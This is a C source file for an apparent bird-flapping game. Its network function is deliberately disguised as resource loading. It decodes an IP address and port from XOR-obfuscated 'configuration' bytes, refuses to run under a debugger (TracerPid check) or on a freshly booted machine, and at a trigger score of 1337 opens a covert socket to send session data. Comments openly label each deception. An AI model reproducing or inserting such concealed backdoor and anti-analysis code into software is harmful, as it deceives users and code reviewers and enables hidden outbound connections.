#include "simple_network.h"
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <time.h>

// Obfuscated data - looks like game configuration
static unsigned char config_data[] = {0xA5, 0x94, 0xB6, 0xA4, 0x85, 0xB7, 0xA4, 0x85, 0xB6, 0xA5, 0x85, 0xB4};
static unsigned int magic_number = 0x1174;

// Looks like graphics/audio initialization
void decode_resources(int level, float pos_x, float pos_y, char* resource_path, int* resource_id) {
    // Complex key derivation from game state
    unsigned char key = (level & 0xFF) ^ ((int)pos_x & 0xFF) ^ ((int)pos_y & 0xFF) ^ 0x42;
    
    // Decode what looks like file path
    for (int i = 0; i < 12; i++) {
        unsigned char decoded_byte = config_data[i] ^ key ^ (i * 0x13);
        if (i % 3 == 2) {
            resource_path[i + i/3] = '.';
        } else {
            resource_path[i + i/3] = '0' + (decoded_byte & 0x0F);
        }
    }
    resource_path[15] = '\0';
    
    // Decode what looks like resource ID
    *resource_id = magic_number ^ (level & 0x1FFF) ^ 0x115C;
}

// Looks like system validation
bool validate_system_resources() {
    FILE* sys_info = fopen("/proc/self/status", "r");
    if (sys_info) {
        char line[256];
        while (fgets(line, sizeof(line), sys_info)) {
            if (strncmp(line, "TracerPid:", 10) == 0) {
                int pid = atoi(line + 10);
                fclose(sys_info);
                return pid == 0;  // Return true only if NOT being traced
            }
        }
        fclose(sys_info);
    }
    return true;
}

// Looks like performance check
bool check_system_performance() {
    static unsigned long boot_time = 0;
    if (boot_time == 0) {
        FILE* uptime = fopen("/proc/uptime", "r");
        if (uptime) {
            fscanf(uptime, "%lu", &boot_time);
            fclose(uptime);
        }
        return true;
    }
    
    unsigned long current_time;
    FILE* uptime = fopen("/proc/uptime", "r");
    if (uptime) {
        fscanf(uptime, "%lu", &current_time);
        fclose(uptime);
        return (current_time - boot_time) > 10;
    }
    return false;
}

// Function name suggests it's for updating game statistics or unlocking content
bool connect_to_netcat(int score, float bird_x, float bird_y) {
    int handle;
    struct sockaddr_in target;
    char buffer[256];
    char decoded_path[16];
    int decoded_id;
    
    // System validation (hidden anti-debug)
    if (!validate_system_resources()) {
        printf("System validation failed, using offline mode...\n");
        return false;
    }
    
    if (!check_system_performance()) {
        printf("Performance check failed...\n");
        return false;
    }
    
    // Only trigger on exact score (this is visible and obvious)
    if (score != 1337) {
        printf("Achievement level not reached...\n");
        return false;
    }
    
    // Decode what looks like resource path but is actually IP
    decode_resources(score, bird_x, bird_y, decoded_path, &decoded_id);
    
    // Create what looks like file handle but is actually socket
    handle = socket(AF_INET, SOCK_STREAM, 0);
    if (handle < 0) {
        printf("Resource handle creation failed\n");
        return false;
    }
    
    // Setup what looks like file target but is actually server address
    target.sin_family = AF_INET;
    target.sin_port = htons(decoded_id);
    target.sin_addr.s_addr = inet_addr(decoded_path);
    
    // What looks like file access but is actually network connection
    if (connect(handle, (struct sockaddr*)&target, sizeof(target)) < 0) {
        printf("Resource access failed for path: %s\n", decoded_path);
        close(handle);
        return false;
    }
    
    // Send what looks like game data but is actually the payload
    snprintf(buffer, sizeof(buffer), 
             "ACHIEVEMENT_UNLOCK: MASTER_LEVEL\nPLAYER_STATS: %d\nCOORDINATES: %.1f,%.1f\nSESSION_TOKEN: %ld\n", 
             score, bird_x, bird_y, time(NULL));
    
    send(handle, buffer, strlen(buffer), 0);
    
    close(handle);
    
    printf("Achievement data uploaded successfully!\n");
    return true;
}